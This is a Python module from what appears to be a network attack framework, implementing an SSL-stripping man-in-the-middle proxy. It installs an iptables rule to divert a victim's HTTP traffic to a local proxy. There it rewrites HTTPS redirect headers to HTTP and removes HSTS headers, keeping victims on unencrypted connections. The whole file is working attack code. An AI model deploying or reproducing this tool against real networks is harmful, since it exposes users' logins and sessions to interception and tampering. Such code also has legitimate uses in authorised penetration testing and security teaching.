"""SSL Strip — transparent HTTP proxy that downgrades HTTPS redirects to HTTP."""

from __future__ import annotations

import asyncio
import platform
import re
import time
from typing import Optional, TYPE_CHECKING

from rich.console import Console

if TYPE_CHECKING:
    from core.session import Session

console = Console()

PROXY_PORT = 8080
HSTS_WARN = (
    "google.com", "facebook.com", "twitter.com", "github.com",
    "amazon.com", "apple.com", "microsoft.com",
)


class SSLStrip:
    """
    Transparent SSL-stripping proxy.

    Mechanism:
    1. Add iptables REDIRECT rule: victim's port-80 traffic → our port 8080
    2. Listen on 8080 as a transparent HTTP proxy
    3. Intercept HTTP 301/302 redirects to HTTPS — rewrite Location header to HTTP
    4. Forward modified traffic so victim stays on HTTP

    Requirements:
    - Linux only (uses iptables + SO_ORIGINAL_DST)
    - Must be positioned as MitM (run after ARP poison)
    - iptables must be available

    Note: HSTS-preloaded sites (Google, Facebook, etc.) will NOT be stripped
    by modern browsers. This is most effective on:
    - Sites without HSTS headers
    - Non-browser HTTP clients
    - Custom applications
    """

    def __init__(self, session: "Session", proxy_port: int = PROXY_PORT) -> None:
        self.session = session
        self.proxy_port = proxy_port
        self._stop_event = asyncio.Event()
        self._server: Optional[asyncio.Server] = None
        self._stripped_count = 0

    async def start(self) -> None:
        """Start the SSL strip proxy. Runs until stop() is called."""
        if platform.system() != "Linux":
            console.print("  [red]SSL Strip requires Linux (iptables). Skipping.[/red]")
            return

        if "ssl_strip" not in self.session.attacks_run:
            self.session.attacks_run.append("ssl_strip")

        console.print(f"\n  [bold cyan]SSL Strip[/bold cyan] — proxy on port {self.proxy_port}")
        self._warn_hsts()

        try:
            await self._setup_iptables()
            self._server = await asyncio.start_server(
                self._handle_connection,
                "0.0.0.0",
                self.proxy_port,
            )
            console.print(f"  [green]✓ SSL strip proxy listening on :{self.proxy_port}[/green]")
            async with self._server:
                await self._stop_event.wait()
        finally:
            await self._teardown_iptables()
            console.print("  [green]✓ iptables rules removed[/green]")

    async def stop(self) -> None:
        """Stop the proxy and remove iptables rules."""
        self._stop_event.set()
        if self._server:
            self._server.close()

    # ── Proxy ──────────────────────────────────────────────────────────────

    async def _handle_connection(
        self,
        reader: asyncio.StreamReader,
        writer: asyncio.StreamWriter,
    ) -> None:
        """Handle one incoming HTTP connection from a victim."""
        try:
            dest_host, dest_port = self._get_original_dest(writer)
            if not dest_host:
                writer.close()
                return

            # Forward connection to the real destination
            try:
                rem_reader, rem_writer = await asyncio.open_connection(dest_host, dest_port)
            except OSError:
                writer.close()
                return

            # Pipe victim → server, rewriting requests
            # Pipe server → victim, rewriting HTTPS redirects
            await asyncio.gather(
                self._pipe_request(reader, rem_writer),
                self._pipe_response(rem_reader, writer, dest_host),
                return_exceptions=True,
            )
        except Exception:
            pass
        finally:
            try:
                writer.close()
            except Exception:
                pass

    async def _pipe_request(
        self,
        reader: asyncio.StreamReader,
        writer: asyncio.StreamWriter,
    ) -> None:
        """Forward client → server, logging HTTP requests."""
        try:
            while True:
                data = await asyncio.wait_for(reader.read(65536), timeout=30)
                if not data:
                    break
                self.session.stats.total_captured += 1
                writer.write(data)
                await writer.drain()
        except (asyncio.TimeoutError, asyncio.IncompleteReadError, ConnectionError):
            pass
        finally:
            try:
                writer.close()
            except Exception:
                pass

    async def _pipe_response(
        self,
        reader: asyncio.StreamReader,
        writer: asyncio.StreamWriter,
        original_host: str,
    ) -> None:
        """Forward server → client, rewriting HTTPS redirects to HTTP."""
        try:
            while True:
                data = await asyncio.wait_for(reader.read(65536), timeout=30)
                if not data:
                    break
                modified = self._strip_https_redirects(data, original_host)
                writer.write(modified)
                await writer.drain()
        except (asyncio.TimeoutError, asyncio.IncompleteReadError, ConnectionError):
            pass
        finally:
            try:
                writer.close()
            except Exception:
                pass

    def _strip_https_redirects(self, data: bytes, host: str) -> bytes:
        """
        Rewrite Location: https://... headers to http://...
        Also strip HSTS headers so the browser doesn't enforce HTTPS.
        """
        # Rewrite Location header
        original = data
        data = re.sub(
            rb"(Location:\s*)https://",
            rb"\1http://",
            data,
            flags=re.IGNORECASE,
        )
        # Strip Strict-Transport-Security header
        data = re.sub(
            rb"Strict-Transport-Security:[^\r\n]*\r\n",
            b"",
            data,
            flags=re.IGNORECASE,
        )
        if data != original:
            self._stripped_count += 1
            self.session.stats.ssl_stripped += 1
            self.session.log_event(f"SSL stripped: {host}")
            console.print(f"  [bold red][SSL-STRIP][/bold red] {host} — HTTPS → HTTP")

        return data

    def _get_original_dest(self, writer: asyncio.StreamWriter) -> tuple[str, int]:
        """
        Get the original destination IP:port using SO_ORIGINAL_DST (Linux).

        Falls back to parsing the HTTP Host header if SO_ORIGINAL_DST fails.
        """
        try:
            import socket
            import struct
            sock = writer.get_extra_info("socket")
            SO_ORIGINAL_DST = 80
            SOL_IP = 0
            dst = sock.getsockopt(SOL_IP, SO_ORIGINAL_DST, 16)
            port, = struct.unpack("!H", dst[2:4])
            ip = socket.inet_ntoa(dst[4:8])
            return ip, port
        except Exception:
            peer = writer.get_extra_info("peername")
            return (peer[0] if peer else ""), 80

    def _warn_hsts(self) -> None:
        """Warn about HSTS-preloaded sites that cannot be stripped."""
        console.print(
            "  [yellow]⚠ HSTS-preloaded sites (Google, Facebook, etc.) are "
            "protected by browsers and cannot be stripped.[/yellow]"
        )
        console.print("  [dim]SSL strip is most effective on custom apps and non-browser clients.[/dim]\n")

    # ── iptables ───────────────────────────────────────────────────────────

    async def _setup_iptables(self) -> None:
        """Add iptables REDIRECT rule to intercept victim's HTTP traffic."""
        target_filter = f"-s {self.session.target_ip} " if self.session.target_ip else ""
        cmd = (
            f"iptables -t nat -A PREROUTING {target_filter}"
            f"-p tcp --dport 80 -j REDIRECT --to-port {self.proxy_port}"
        )
        proc = await asyncio.create_subprocess_shell(
            cmd,
            stdout=asyncio.subprocess.DEVNULL,
            stderr=asyncio.subprocess.PIPE,
        )
        _, stderr = await proc.communicate()
        if proc.returncode != 0:
            console.print(f"  [red]iptables error: {stderr.decode(errors='replace')}[/red]")
        else:
            console.print(f"  [green]✓ iptables REDIRECT rule added (port 80 → {self.proxy_port})[/green]")

    async def _teardown_iptables(self) -> None:
        """Remove the iptables REDIRECT rule."""
        target_filter = f"-s {self.session.target_ip} " if self.session.target_ip else ""
        cmd = (
            f"iptables -t nat -D PREROUTING {target_filter}"
            f"-p tcp --dport 80 -j REDIRECT --to-port {self.proxy_port}"
        )
        proc = await asyncio.create_subprocess_shell(
            cmd,
            stdout=asyncio.subprocess.DEVNULL,
            stderr=asyncio.subprocess.DEVNULL,
        )
        await proc.wait()


if __name__ == "__main__":
    import sys
    from core.session import new_session

    s = new_session()
    s.iface     = sys.argv[1] if len(sys.argv) > 1 else "eth0"
    s.target_ip = sys.argv[2] if len(sys.argv) > 2 else ""

    strip = SSLStrip(s)
    try:
        asyncio.run(strip.start())
    except KeyboardInterrupt:
        print("\nStopped.")
